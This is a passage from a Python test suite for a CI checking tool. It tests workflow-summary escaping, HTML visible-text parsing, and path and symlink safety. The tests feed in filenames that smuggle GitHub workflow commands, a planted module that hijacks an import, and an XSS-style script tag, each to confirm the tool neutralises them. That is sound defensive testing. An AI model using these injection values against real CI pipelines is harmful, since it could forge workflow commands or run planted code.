        self.assertTrue(body and all(ln.startswith("    ") for ln in body),
                        "every report line in the job summary is indented, so report text cannot leave the code block")
        wf_dir = d / ".github" / "workflows"
        wf_dir.mkdir(parents=True, exist_ok=True)
        (wf_dir / "ci.yml").write_text("jobs:\n  t:\n    steps:\n      - uses: actions/checkout@v4\n")
        subprocess.run(["git", "add", ".github/workflows/ci.yml"], cwd=d, check=True)
        subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-q", "-m", "unpinned action"], cwd=d, check=True)
        strict_res = subprocess.run(["bash", "-c", script], cwd=d, env={**env, "INPUT_STRICT": "true", "WORDS_TARGETS": ""}, capture_output=True, text=True)
        self.assertEqual(strict_res.returncode, 1, strict_res.stdout + strict_res.stderr)
        self.assertIn("unpinned GitHub Action", strict_res.stdout)
        env["WORDS_TARGETS"] = "https://example.com/\n"
        bad = subprocess.run(["bash", "-c", script], cwd=d, env=env, capture_output=True, text=True)
        self.assertEqual(bad.returncode, 2)
        self.assertEqual(bad.stderr, "", "stderr must be captured inside stop-commands, not leaked raw")
        import re as _re
        blocks = _re.findall(r"^::stop-commands::([0-9a-f]{32})\n(.*?)\n::\1::$", bad.stdout, _re.M | _re.S)
        self.assertTrue(
            any("--local-only refuses URLs: https://example.com/" in body and "::stop-commands::" not in body
                for _, body in blocks),
            bad.stdout,
        )
        (d / "secrets.py").write_text("print('PLANTED_SECRETS_EXECUTED')\ndef token_hex(n): return '0' * (2 * n)\n")
        env_py = {**env, "WORDS_TARGETS": "page.html\n", "PYTHONPATH": "."}
        guarded = subprocess.run(["bash", "-c", script], cwd=d, env=env_py, capture_output=True, text=True)
        self.assertEqual(guarded.returncode, 0, guarded.stderr)
        self.assertNotIn("PLANTED_SECRETS_EXECUTED", guarded.stdout + guarded.stderr)
        self.assertNotIn("::stop-commands::" + "0" * 32, guarded.stdout)

    def test_rendered_output_escapes_newlines_in_filenames_so_cli_cannot_emit_workflow_commands(self):
        import io
        import os
        from contextlib import redirect_stderr
        from unittest.mock import patch
        from overbuilt import cli as cli_mod
        from overbuilt.common import safe_text

        self.assertEqual(safe_text("bad\udc80byte"), "bad\\udc80byte")
        safe_text("bad\udc80byte").encode("utf-8")

        bad_name = "tests/test_ok\n::error::injected\r##[error]x\x9b.py"
        padded = ("def test_injected():\n    a = Mock(); b = Mock(); c = Mock(); d = Mock()\n"
                  "    assert a is not None\n")
        d = repo({"app.py": "x = 1\n"}, {"app.py": "x = 1\n" + "y = 2\n" * 5, bad_name: padded})
        r = tests_check.run("main", DEFAULTS, d)
        self.assertTrue(r["flags"], "fixture must emit a flag naming the hostile file")
        rendered = tests_check.render(r)
        self.assertIn("\\n::error::injected\\r##\\[error]x\\x9b.py", rendered)
        self.assertNotIn("##[", rendered)
        self.assertFalse(any(ln.lstrip().startswith("::") for ln in rendered.splitlines()), rendered)
        cli = subprocess.run([sys.executable, "-m", "overbuilt", "tests", "--base", "main"],
                             cwd=d, env={**os.environ, "PYTHONPATH": str(ROOT)},
                             capture_output=True, text=True)
        self.assertEqual(cli.returncode, 0, cli.stderr)
        self.assertNotIn("##[", cli.stdout)
        self.assertFalse(any(ln.lstrip().startswith("::") for ln in cli.stdout.splitlines()), cli.stdout)
        cli_json = subprocess.run([sys.executable, "-m", "overbuilt", "tests", "--json", "--base", "main"],
                                  cwd=d, env={**os.environ, "PYTHONPATH": str(ROOT)},
                                  capture_output=True, text=True)
        self.assertEqual(cli_json.returncode, 0, cli_json.stderr)
        self.assertNotIn("##[", cli_json.stdout)
        self.assertEqual(json.loads(cli_json.stdout)["new_tests"][0]["file"], bad_name)
        judged = words_check.render("a", {"words": 0, "flagged": [], "share": 0.0}, "first\n::notice::x\n##[error]y")
        self.assertNotIn("##[", judged)
        self.assertFalse(any(ln.lstrip().startswith("::") for ln in judged.splitlines()), judged)
        arg_err = subprocess.run([sys.executable, "-m", "overbuilt", "tests", "--bad\n::error::arg"],
                                 cwd=d, env={**os.environ, "PYTHONPATH": str(ROOT)},
                                 capture_output=True, text=True)
        self.assertEqual(arg_err.returncode, 2)
        self.assertEqual(len(arg_err.stderr.splitlines()), 1, arg_err.stderr)
        self.assertFalse(any(ln.lstrip().startswith("::") for ln in arg_err.stderr.splitlines()), arg_err.stderr)
        buf = io.StringIO()
        with patch.object(cli_mod.tests_check, "run", side_effect=RuntimeError("boom\n::error::x")), \
             patch.object(cli_mod, "repo_root", return_value=d), \
             redirect_stderr(buf):
            rc = cli_mod.main(["tests"])
        self.assertEqual(rc, 2)
        self.assertEqual(len(buf.getvalue().splitlines()), 1, buf.getvalue())
        self.assertNotIn("Traceback", buf.getvalue())
        self.assertIn("RuntimeError", buf.getvalue())
        self.assertFalse(any(ln.lstrip().startswith("::") for ln in buf.getvalue().splitlines()), buf.getvalue())

    def test_words_check_honours_never_flag_list_as_data(self):
        import os
        page = "<p>Not investment\nadvice. zero trackers.</p><p>Member FDIC. Welcome to our site.</p>"
        both = words_check.check(page)
        self.assertEqual(len(both["flagged"]), 3, both["flagged"])
        kept = words_check.check(page, never_flag=["not  investment   advice", "member fdic"])
        self.assertEqual([f["sentence"] for f in kept["flagged"]], ["zero trackers.", "Welcome to our site."])
        self.assertEqual(kept["skipped"], 2)
        self.assertNotIn("Not investment", kept["text"])
        self.assertIn("zero trackers.", kept["text"])
        self.assertIn("2 skipped by never-flag", words_check.render("p.html", kept))
        d = Path(tempfile.mkdtemp(prefix="overbuilt-neverflag-"))
        MADE.append(d)
        (d / "page.html").write_text(page)
        (d / ".overbuilt.toml").write_text('words_never_flag = ["Not investment advice", "Member FDIC"]\n')
        cli = subprocess.run([sys.executable, "-m", "overbuilt", "words", "--json", "page.html"],
                             cwd=d, env={**os.environ, "PYTHONPATH": str(ROOT)},
                             capture_output=True, text=True)
        self.assertEqual(cli.returncode, 0, cli.stderr)
        data = json.loads(cli.stdout)["page.html"]
        self.assertEqual([f["sentence"] for f in data["flagged"]], ["zero trackers.", "Welcome to our site."])
        self.assertEqual(data["skipped"], 2)
        echo_cmd = f'{sys.executable} -c "import sys; print(sys.stdin.read())"'
        judged = words_check.judge(kept["text"], echo_cmd)
        self.assertNotIn("Not investment", judged)
        self.assertIn("zero trackers.", judged)
        plain_judge = words_check.judge(both["text"], echo_cmd)
        self.assertIn("Not investment advice.", plain_judge)

    def test_break_check_skips_comments_strings_and_docstrings(self):
        self.assertIsNone(break_check.flip('msg = "at least 3 letters or digits and no control"', "common.py"))
        self.assertIsNone(break_check.flip("x = 1  # if a and b", "shop.py"))
        self.assertIsNone(break_check.flip("const x = 1; // a && b", "app.js"))
        self.assertEqual(break_check.flip("if a and b:  # or c", "shop.py"), "if a or b:  # or c")
        self.assertEqual(
            break_check.flip("fn f<'a>(x: &'a str) -> bool { a && b }", "lib.rs"),
            "fn f<'a>(x: &'a str) -> bool { a || b }",
        )
        self.assertEqual(break_check._prose_lines("ui.js", b"const re = /[/*]/;\nif (a && b) {}\n"), set())
        self.assertEqual(break_check.flip("[[ $# -gt 0 ]] && shift", "run.sh"), "[[ $# -gt 0 ]] || shift")
        self.assertEqual(break_check.flip("if [ $# == 2 ]; then", "run.sh"), "if [ $# != 2 ]; then")
        self.assertEqual(break_check.flip("name=${1#--} || exit 1", "run.sh"), "name=${1#--} && exit 1")
        self.assertEqual(break_check.flip('<li v-if="a == b && ok">', "App.vue"), '<li v-if="a != b && ok">')
        d = repo(
            {"app.py": "def ok(a, b):\n    return True\n", "ui.js": "export const x = 1;\n",
             "tests/test_app.py": "import unittest, app\nclass T(unittest.TestCase):\n"
                                  "    def test_ok(self): self.assertFalse(app.ok(True, False))\n"},
            {"app.py": 'def ok(a, b):\n    """Check whether a and b are true.\n    Returns a or b.\n    """\n'
                       '    note = "a and b"\n    return a and b\n',
             "ui.js": "/*\n a && b\n true\n*/\nconst re = /[/*]/;\nexport const x = 1;\n"},
        )
        res = break_check.run("main", [sys.executable, "-m", "unittest", "-q", "tests/test_app.py"],
                              common.DEFAULTS, cwd=d, samples=5)
        self.assertEqual(res["candidates"], 1, res)
        self.assertEqual(res["noticed"], 1, res)

    def test_words_check_reports_needs_browser_for_script_drawn_pages(self):
        import os
        spa = '<!doctype html><html><body><div id="root"></div><script src="/app.js"></script></body></html>'
        r = words_check.check(spa)
        self.assertTrue(r["needs_browser"])
        out = words_check.render("spa.html", r)
        self.assertIn("cannot check", out)
        self.assertNotIn("nothing flagged", out)
        plain = words_check.check("<!-- <script src='/x.js'></script> --><p>Short plain note.</p>")
        self.assertFalse(plain["needs_browser"])
        self.assertIn("nothing flagged", words_check.render("note.html", plain))
        rich = words_check.check("<p>" + " ".join(["word"] * 25) + "</p><script src='/a.js'></script>")
        self.assertFalse(rich["needs_browser"])
        custom = words_check.check("<script-box></script-box>")
        self.assertFalse(custom["needs_browser"])
        unclosed_comments = words_check.check('<script>const x="' + '<!--' * 20000 + '";</script>')
        self.assertTrue(unclosed_comments["needs_browser"])
        d = Path(tempfile.mkdtemp(prefix="overbuilt-spa-"))
        MADE.append(d)
        (d / "spa.html").write_text(spa)
        cli = subprocess.run([sys.executable, "-m", "overbuilt", "words", "--strict", "--judge", f"{sys.executable} -c 'raise SystemExit(9)'", "spa.html"],
                             cwd=d, env={**os.environ, "PYTHONPATH": str(ROOT)}, capture_output=True, text=True)
        self.assertEqual(cli.returncode, 1, cli.stderr)
        self.assertIn("cannot check", cli.stdout)

    def test_words_parser_handles_edge_case_html_and_unclosed_comments(self):
        cases = [
            ("<script>bad</script ><p>Spaced end.</p>", ["Spaced end."]),
            ("<script>bad</script\n><p>Newline end.</p>", ["Newline end."]),
            ("<svg width='1' /><p>Keep me.</p><svg><path d='M0 0'/></svg>", ["Keep me."]),
            ("<svg/><p>Keep A.</p></svg><p>Keep B.</p>", ["Keep A.", "Keep B."]),
            ("<script data-base=/app/>var x=1;</script><p>Slash attr.</p>", ["Slash attr."]),
            ('<svg aria-label="a > b" /><p>Quoted gt.</p>', ["Quoted gt."]),
            ("<!-- <svg> --><p>After comment.</p><svg><circle r='1'/></svg>", ["After comment."]),
            ("<!--><p>Short one.</p><!---><p>Short two.</p>", ["Short one.", "Short two."]),
            ("<!---><p>TODO</p><!-- later -->", ["TODO"]),
            ("<div><pre>TODO&#10;No tracking</pre></div>", ["TODO", "No tracking"]),
            ("<body>No\ntracking<iframe><p></p></iframe></body>", ["No tracking"]),
            ("<span>We do not\ntrack you.</span>", ["We do not track you."]),
            ("<template><svg><foreignObject>TODO</foreignObject></svg></template><p>Visible.</p>", ["Visible."]),
            ("<textarea/>No&#32;tracking</textarea>", ["No tracking"]),
            ("<p>Hi</p></", ["Hi", "</"]),
            ("<html><head><title>T</title><body><p>Omitted head close.</p></body></html>", ["Omitted head close."]),
            ("<head><title>T</title><p>Omitted body too.</p>", ["Omitted body too."]),
            ("<head><title>T</title>Bare text after head.", ["Bare text after head."]),
            ("<script/>var x = '<script>';</script><p>After self-closed script.</p>", ["After self-closed script."]),
            ("<noscript><script></noscript><p>TODO</p>", ["TODO"]),
            ("<p>Hi</p><![CDATA[><p>TODO</p>", ["Hi", "TODO"]),
            ("x<y and TODO", ["x<y and TODO"]),
            ("a <! and TODO", ["a <!", "and TODO"]),
            ("<p>Hi</p><! TODO", ["Hi", "<!", "TODO"]),
            ("<p>Hi</p><? TODO", ["Hi", "<?", "TODO"]),
            ("<p>Hi</p>1 <", ["Hi", "1 <"]),
            ("<p>&lt;script&gt; literal &amp; safe.</p>", ["<script> literal & safe."]),
        ]
        for raw, want in cases:
            self.assertEqual(words_check.sentences(words_check.visible_text(raw)), want, raw)
        # Plain prose with <! and HTML <title>&lt;script&gt;</title> stay checkable
        plain_bang = words_check.check("a <! and TODO")
        self.assertFalse(plain_bang["needs_browser"])
        self.assertEqual(len(plain_bang["flagged"]), 1)
        self.assertFalse(words_check.check("<title>&lt;script&gt;</title><p>Hi</p>")["needs_browser"])
        self.assertFalse(words_check.check("<iframe><ſcript></iframe>")["needs_browser"])
        # Foreign-content allowlist refuses non-icon <svg> and non-empty <math> loudly
        for foreign in (
            "<svg><p>Breakout</p></svg>", "<svg><text>Chart</text></svg>",
            "<svg><svg></svg></svg>", "<svg><![cdata[x]]></svg>",
            '<svg><foreignObject width="0" height="0"><p>TODO</p></foreignObject></svg>',
            "<svg>stray text</svg>", "<svg><style><p>TODO</p></style></svg>",
            "<svg><fence/></svg>", "<svg><desc><style/>TODO</desc></svg>",
            "<svg></br><desc>TODO</desc></svg >", "<svg></p><desc>TODO</desc></svg>",
            "<svg></desc><desc>TODO</desc></svg>",
            "<math><mtext>2+2</mtext></math>", "<math><!--x--></math>",
            "<math><script/></math><p>TODO</p>",
            "<body><script>document.body.append(1);/*<!--<script></script >TODO*/</script>",
            "<span><template shadowrootmode=open>TODO</template ></span>",
            "<plaintext/><svg><desc>TODO</desc></svg >",
            "<plaintext>TODO",
        ):
            self.assertTrue(words_check.check(foreign)["needs_browser"], foreign)
        # Icon <svg> with allowlisted drawing tags + title/desc/style stays checkable
        icon = '<svg><title>Icon</title><defs><linearGradient><stop/></linearGradient></defs><g><path d="M0 0"/></g></svg><p>Clean.</p>'
        self.assertFalse(words_check.check(icon)["needs_browser"])
        self.assertEqual(words_check.sentences(words_check.visible_text(icon)), ["Clean."])
        # Unfinished tag/CDATA tails keep findings where visible and set needs_browser=True
        tail_tag = words_check.check("<p>Hi</p>x<y and TODO")
        self.assertTrue(tail_tag["needs_browser"] and len(tail_tag["flagged"]) == 1)
        ta_self = words_check.check("<textarea/><!-- TODO -->")
        self.assertTrue(ta_self["needs_browser"] and len(ta_self["flagged"]) == 1)
        self.assertTrue(words_check.check("<p>Before.</p><div class='unclosed'")["needs_browser"])
        self.assertTrue(words_check.check("<math><mtext><![CDATA[unclosed")["needs_browser"])
        # Oversized numeric charrefs in attributes and text must not raise ValueError
        for big in ('<a title="&#' + '1' * 4301 + ';">TODO</a>', '&#' + '1' * 4301 + '; TODO'):
            r = words_check.check(big)
            self.assertEqual(len(r["flagged"]), 1, big)
        # Rule 1 (refuse at EOF) & Rule 2 (scripts at any depth, including raw-text noscript, + iframe/noframes skipped)
        self.assertTrue(words_check.check('<svg><script href="x"/></svg>')["needs_browser"])
        self.assertTrue(words_check.check("<noscript><script src=x></script></noscript>")["needs_browser"])
        self.assertTrue(words_check.check("<script src=x></script><iframe>" + "<img> " * 20 + "</iframe>")["needs_browser"])
        self.assertTrue(words_check.check("<script src=x></script><textarea/>" + " &nbsp;" * 20 + "</textarea>")["needs_browser"])
        unclosed = words_check.check("<p>" + "word " * 25 + "TODO.</p><svg><path><p>prose</p>")
        self.assertTrue(unclosed["needs_browser"] and len(unclosed["flagged"]) == 1)
        self.assertIn("TODO.", words_check.render("u.html", unclosed))
        self.assertTrue(words_check.check("<p>" + "word " * 25 + "</p><textarea>unclosed")["needs_browser"])
        self.assertTrue(words_check.check("<script>TODO")["needs_browser"])
        self.assertTrue(words_check.check("<template/>TODO")["needs_browser"])
        self.assertTrue(words_check.check("<title/>TODO")["needs_browser"])
        # Forced parser ValueError falls back to needs_browser=True without crashing
        orig_feed = words_check._VisibleTextParser.feed
        try:
            words_check._VisibleTextParser.feed = lambda self, data: (_ for _ in ()).throw(ValueError("boom"))
            self.assertTrue(words_check.check("<p>Safe.</p>")["needs_browser"])
        finally:
            words_check._VisibleTextParser.feed = orig_feed
        # Non-ASCII lookalike (<ſcript>) never folds to <script>; unclosed comments & deep unmatched tags stay linear
        folded = words_check.check("<ſcript>alert(1)</ſcript><p>Visible.</p>")
        self.assertFalse(folded["needs_browser"])
        self.assertIn("Visible.", folded["text"])
        many = words_check.check("<p>Before.</p>" + "<!--" * 20000)
        self.assertEqual(words_check.sentences(many["text"]), ["Before."])
        self.assertFalse(many["needs_browser"])
        deep = words_check.check("<template>" * 4000 + "</p>" * 4000)
        self.assertEqual(deep["words"], 0)
        self.assertTrue(deep["needs_browser"])
        # Non-pre end tags or table start tags inside <pre> refuse loudly (needs_browser=True) instead of guessing
        for bad_pre in (
            "<div><pre>x</div><p>No\ntracking.</p>",
            "<pre><td></pre>No\ntracking.",
            "<table><tr><td><pre>x</tfoot>Text\nAt a glance: hours",
            "<body><pre>x</body>Text\nAt a glance: hours",
            "<pre><colgroup>",
        ):
            self.assertTrue(words_check.check(bad_pre)["needs_browser"], bad_pre)
        for ok_pre, want_pre in (
            ("<pre><code>a\nb</code></pre>", ["a", "b"]),
            ("<pre><span>a</span>\nb</pre>", ["a", "b"]),
            ("<pre><button>Copy</button><code>x</code></pre>", ["Copy", "x"]),
        ):
            r_pre = words_check.check(ok_pre)
            self.assertFalse(r_pre["needs_browser"], ok_pre)
            self.assertEqual(words_check.sentences(r_pre["text"]), want_pre, ok_pre)
        # Unfinished end tags at EOF are incomplete and not prose (including plain-text fallback path)
        for bad_end in ('<script src=app.js></script></p title="' + "abc " * 25 + '"', '</p title="No tracking.'):
            r_end = words_check.check(bad_end)
            self.assertTrue(r_end["needs_browser"] and r_end["incomplete"] and r_end["words"] == 0, bad_end)
        self.assertEqual(len(words_check.check("<p>Intro</p><noscript><textarea></noscript></!No tracking.")["flagged"]), 1)
        # Timing-independent O(1) lookup proof for skip_stack
        class _CountedList(list):
            ops = 0
            def __getitem__(self, k):
                res = super().__getitem__(k)
                self.ops += len(res) if isinstance(k, slice) else 1
                return res
            def __contains__(self, x): self.ops += len(self); return super().__contains__(x)
            def __iter__(self):
                for x in super().__iter__(): self.ops += 1; yield x
            def __reversed__(self):
                for x in super().__reversed__(): self.ops += 1; yield x
            def index(self, *a): self.ops += len(self); return super().index(*a)
            def count(self, x): self.ops += len(self); return super().count(x)
        p_lin = words_check._VisibleTextParser()
        p_lin.skip_stack = _CountedList()
        p_lin.feed("<template>" * 200 + "</p>" * 200 + "</template>" * 200)
        p_lin.close()
        self.assertEqual(len(p_lin.skip_stack), 0)
        self.assertLess(p_lin.skip_stack.ops, 1000, f"expected linear ops, got {p_lin.skip_stack.ops}")

    def test_old_and_break_support_monorepo_package_dir_and_untracked_links(self):
        # Monorepo sub-package: runner & deps live in untracked apps/api/node_modules; sibling test ignored
        base_files = {
            "apps/api/calc.py": "def price(n):\n    return n\n",
            "apps/api/tests/test_calc.py": "from calc import price\nimport dep\nassert price(2) == 2 and dep.OK\n",
            "apps/web/tests/test_web.py": "assert True\n",
        }
        head_files = {
            "apps/api/calc.py": "def price(n):\n    return n + 1 if n >= 10 else n\n",
            "apps/api/tests/test_calc.py": "from calc import price\nimport dep\nassert price(10) == 11 and dep.OK\n",
            "apps/web/other.py": "def flag(x):\n    return x == 1\n",
            "apps/web/tests/test_web.py": "assert 1 == 1\n",
            "apps/newpkg/mod.py": "def f(x):\n    return x == 1\n",
            "apps/newpkg/tests/test_mod.py": "assert True\n",
        }
        d = repo(base_files, head_files)
        nm = d / "apps/api/node_modules"
        nm.mkdir()
        (nm / "dep.py").write_text("OK = True\n")
        runner = [sys.executable, "-c",
                  "import pathlib, runpy, sys; sys.path[:0] = ['.', 'node_modules']; "
                  "assert pathlib.Path.cwd().name == 'api'; "
                  "assert sys.argv[1:] == ['./tests/test_calc.py'], sys.argv; "
                  "runpy.run_path(sys.argv[1])", "{tests}"]
        r_old = old_check.run("main", runner, DEFAULTS, cwd=d,
                              package_dir="apps/api", links=["apps/api/node_modules"])
        self.assertEqual(r_old["outcome"], "noticed", r_old)
        self.assertEqual(r_old["test_files"], ["apps/api/tests/test_calc.py"])
        self.assertTrue((nm / "dep.py").is_file(), "untracked linked folder must stay intact after cleanup")
        # Running from a brand-new test folder (missing on main) with no new options still copies tests and flags unnoticed
        d_newtests = repo(
            {"calc.py": "def f(x):\n    return x\n"},
            {"calc.py": "def f(x):\n    return x + 1\n", "tests/test_calc.py": "assert True\n"},
        )
        r_nt = old_check.run("main", [sys.executable, "test_calc.py"], DEFAULTS, cwd=d_newtests / "tests")
        self.assertEqual((r_nt["outcome"], old_check.flagged(r_nt)), ("unnoticed", True), r_nt)
        # Missing package folder on HEAD skips cleanly
        r_new = old_check.run("main", [sys.executable, "-c", "pass"], DEFAULTS, cwd=d, package_dir="apps/newpkg")
        self.assertEqual((r_new["outcome"], old_check.flagged(r_new)), ("unnoticed", True), r_new)
        # Staged-but-uncommitted file under a --link folder is refused by _resolve_links
        (d / "apps/api/staged_dir").mkdir()
        (d / "apps/api/staged_dir/f.txt").write_text("x\n")
        subprocess.run(["git", "add", "apps/api/staged_dir/f.txt"], cwd=d, check=True)
        with self.assertRaises(Fail):
            old_check.run("main", runner, DEFAULTS, cwd=d, package_dir="apps/api", links=["apps/api/staged_dir"])
        subprocess.run(["git", "reset", "-q", "HEAD", "--", "apps/api/staged_dir/f.txt"], cwd=d, check=True)
        # Config-driven break_check scopes candidates to apps/api (ignoring apps/web/other.py & apps/newpkg/mod.py)
        cfg = dict(DEFAULTS, package_dir="apps/api", link_into_trees=["apps/api/node_modules"])
        b_cmd = [sys.executable, "-c",
                 "import sys, runpy; sys.path[:0] = ['.', 'node_modules']; runpy.run_path('tests/test_calc.py')"]
        r_brk = break_check.run("main", b_cmd, cfg, cwd=d, samples=5)
        self.assertEqual((r_brk["candidates"], r_brk["noticed"], r_brk["unnoticed"]), (1, 1, 0), r_brk)
        # Refuse tracked paths, .git, escaping paths, symlinks, overlapping links, and missing dirs
        ext = Path(tempfile.mkdtemp(prefix="overbuilt-ext-"))
        MADE.append(ext)
        (d / "apps/api/ext_link").symlink_to(ext)
        for bad_links in (["apps/api/tests"], [".git"], ["../outside"], ["/etc"], ["apps/api/ext_link"],
                          ["apps/api/missing"], ["apps/api", "apps/api/node_modules"], ["apps/api/node_modules "]):
            with self.assertRaises(Fail, msg=str(bad_links)):
                old_check.run("main", runner, DEFAULTS, cwd=d, package_dir="apps/api", links=bad_links)
        with self.assertRaises(Fail):
            old_check.run("main", runner, DEFAULTS, cwd=d, package_dir=" apps/api")
        # Without --package-dir, break_check keeps main's behavior even when cwd maps to a tracked in-repo symlink in HEAD
        d_sym = repo(
            {"src/calc.py": "def price(n):\n    return n\n",
             "src/test_calc.py": "from calc import price\nassert price(2) == 2\n"},
            {"src/calc.py": "def price(n):\n    return n + 1 if n >= 10 else n\n",
             "src/test_calc.py": "from calc import price\nassert price(10) == 11\n"},
        )
        g_sym = lambda *a: subprocess.run(
            ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a],
            cwd=d_sym, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        (d_sym / "alias").symlink_to("src")
        g_sym("add", "alias")
        g_sym("commit", "-q", "-m", "track in-repo dir symlink")
        (d_sym / "alias").unlink()
        (d_sym / "alias").mkdir()  # uncommitted real folder in caller's tree; HEAD still tracks alias -> src
        r_sym = break_check.run("main", [sys.executable, "-c",
                                "import sys, runpy; sys.path.insert(0, '.'); runpy.run_path('test_calc.py')"],
                                DEFAULTS, cwd=d_sym / "alias", samples=5)
        self.assertEqual((r_sym["candidates"], r_sym["noticed"], r_sym["unnoticed"]), (1, 1, 0), r_sym)
        # _unmount_links refuses to follow a parent dir swapped for a symlink to the host
        wt = Path(tempfile.mkdtemp(prefix="overbuilt-wt-"))
        host = Path(tempfile.mkdtemp(prefix="overbuilt-host-"))
        MADE.extend([wt, host])
        (host / "keep").symlink_to(ext)
        (wt / "sub").mkdir()
        copy_wt = break_check.Copy(wt)
        mounted_wt: list[tuple[break_check.Copy, Path]] = []
        break_check._mount_links(copy_wt, [(Path("sub/keep"), ext)], mounted_wt)
        (wt / "sub/keep").unlink()
        (wt / "sub").rmdir()
        (wt / "sub").symlink_to(host)
        break_check._unmount_links(mounted_wt)
        self.assertTrue((host / "keep").is_symlink(), "_unmount_links must never unlink through a swapped parent")
        # Tracked symlink that only escapes after mounting --link causes old_check to skip safely
        d_esc = repo(base_files, {"apps/api/calc.py": "def price(n):\n    return n + 2\n"})
        g_esc = lambda *a: subprocess.run(
            ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a],
            cwd=d_esc, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        g_esc("checkout", "-q", "main")
        (d_esc / "apps/api/alias_dep.py").symlink_to("node_modules/dep.py")
        g_esc("add", "apps/api/alias_dep.py")
        g_esc("commit", "-q", "-m", "add tracked link on main")
        g_esc("checkout", "-q", "-b", "feat-esc")
        for rel_p, body in head_files.items():
            p = d_esc / rel_p
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(body)
        g_esc("add", ".")
        g_esc("commit", "-q", "-m", "change")
        (d_esc / "apps/api/node_modules").mkdir()
        (d_esc / "apps/api/node_modules/dep.py").write_text("OK = True\n")
        r_esc = old_check.run("main", runner, DEFAULTS, cwd=d_esc,
                              package_dir="apps/api", links=["apps/api/node_modules"])
        self.assertEqual(r_esc["outcome"], "skipped", r_esc)
        self.assertIn("leads out of the repository", r_esc["why"])
        # Explicit --package-dir "." / "" / "./" is rejected in both old and break (config "" still means unset)
        for bad_pkg in (".", "", "./", "./."):
            with self.assertRaises(common.Fail, msg=f"old should reject package_dir={bad_pkg!r}"):
                old_check.run("main", runner, DEFAULTS, cwd=d, package_dir=bad_pkg)
            with self.assertRaises(common.Fail, msg=f"break should reject package_dir={bad_pkg!r}"):
                break_check.run("main", runner, DEFAULTS, cwd=d, package_dir=bad_pkg)
        with self.assertRaises(common.Fail):
            common.clean_rel_path(".", "package_dir", allow_empty=True)
        self.assertEqual(common.clean_rel_path("", "package_dir", allow_empty=True), "")
        # Trailing-space worktree path (even beside a sibling without the trailing space) must not crash old or break
        sp_parent = Path(tempfile.mkdtemp(prefix="overbuilt-sp-"))
        MADE.append(sp_parent)
        sp_plain = sp_parent / "project"
        sp_space = sp_parent / "project "
        sp_plain.mkdir()
        g_sp = lambda cwd, *a: subprocess.run(
            ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", *a],
            cwd=cwd, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )
        g_sp(sp_plain, "init", "-q", "-b", "main")
        (sp_plain / "calc.py").write_text("def price(n):\n    return n + 1\n")
        (sp_plain / "test_calc.py").write_text("import calc\nassert calc.price(1) == 2\n")
        g_sp(sp_plain, "add", ".")
        g_sp(sp_plain, "commit", "-q", "-m", "base")
        g_sp(sp_plain, "worktree", "add", "-q", "-b", "feat-sp", str(sp_space), "main")
        (sp_space / "calc.py").write_text("def price(n):\n    return n + 2\n")
        g_sp(sp_space, "add", "calc.py")
        g_sp(sp_space, "commit", "-q", "-m", "code only")
        self.assertEqual(common.repo_root(sp_space), sp_space.resolve())
        r_sp_old = old_check.run("main", [sys.executable, "test_calc.py"], DEFAULTS, cwd=sp_space)
        self.assertEqual(r_sp_old["outcome"], "skipped", r_sp_old)
        # With no new options, implicit cwd resolution stays deferred until after early returns (matches main)
        below_cwd = sp_space / "sub"
        below_cwd.mkdir()
        from unittest.mock import patch
        with patch.object(common, "repo_root", return_value=below_cwd), \
             patch.object(old_check, "repo_root", return_value=below_cwd):
            r_below = old_check.run("main", [sys.executable, "test_calc.py"], DEFAULTS, cwd=sp_space)
        self.assertEqual(r_below["outcome"], "skipped", r_below)
        r_sp_break = break_check.run("main", [sys.executable, "-c",
                                     "import calc; assert calc.price(1) == 3"], DEFAULTS, cwd=sp_space, samples=5)
        self.assertEqual((r_sp_break["candidates"], r_sp_break["noticed"]), (1, 1), r_sp_break)
        # break refuses running from inside a --link folder so mutations stay inside the temporary checkout
        (sp_space / "untracked/tools").mkdir(parents=True)
        with self.assertRaises(common.Fail):
            break_check.run("main", [sys.executable, "-c", "pass"], DEFAULTS,
                            cwd=sp_space / "untracked/tools", links=["untracked"])

    def test_default_globs_classify_checksums_and_e2e_scripts(self):
        for p in ("manifest.sha256", "release/hashes.sha256", "go.sum", "lib/hashes.sum", "docs/e2e-demo.mjs"):
            self.assertEqual(common.kind(p, common.DEFAULTS), "ignored", p)
        for p in ("e2e-smoke.mjs", "scripts/e2e-login.mjs", "app/scripts/e2e-login.mjs", "apps/web/scripts/e2e-login.mjs",
                  "scripts/e2e-flow.sh", "scripts/e2e-run.bash", "scripts/e2e-check.cjs"):
            self.assertEqual(common.kind(p, common.DEFAULTS), "test", p)
        for p in ("e2e-service/main.py", "src/e2e-encryption.ts", "src/e2e-encryption.mjs", "src/fixtures/routes.ts"):
            self.assertEqual(common.kind(p, common.DEFAULTS), "code", p)
        # Reordered implicit defaults keep the e2e fallback; explicit test_globs in .overbuilt.toml replaces it
        reordered = list(reversed(common.DEFAULTS["test_globs"]))
        self.assertEqual(common.kind("scripts/e2e-login.mjs", dict(common.DEFAULTS, test_globs=reordered)), "test")
        for globs in (common.DEFAULTS["test_globs"], reordered):
            explicit = repo({".overbuilt.toml": f"test_globs = {json.dumps(globs)}\n"}, {"a.py": "x = 1\n"})
            self.assertEqual(common.kind("scripts/e2e-login.mjs", load_config(explicit)), "code")
        # Existing user slash-free globs keep matching across directories (never narrowed)
        self.assertEqual(common.kind("tests/login.py", dict(common.DEFAULTS, test_globs=["test*"])), "test")

    def test_words_our_process_context(self):
        # #25 (items 1-2): bare "our process" in nav labels and service descriptions stays unflagged; page-making prose is caught
        nav_page = ('<nav><a href="/">Home</a> <a href="/process">Our process</a> <a href="/team">Meet the Team</a></nav>'
                    '<p>Explore the framework that drives our process.</p>')
        self.assertEqual(words_check.check(nav_page)["flagged"], [])
        self.assertEqual(len(words_check.check("<p>Read our editorial process before publishing.</p>")["flagged"]), 1)
        self.assertEqual(len(words_check.check("<p>Our methodology explains how we select sources.</p>")["flagged"]), 1)

    def test_words_flags_self_narrating_presentation_copy(self):
        # #31: presentation-bound style narration is flagged; ordinary prose passes
        meta = words_check.check(
            "<p>Grouped into 3 plain-English tiers.</p>"
            "<p>A plain-language guide.</p>"
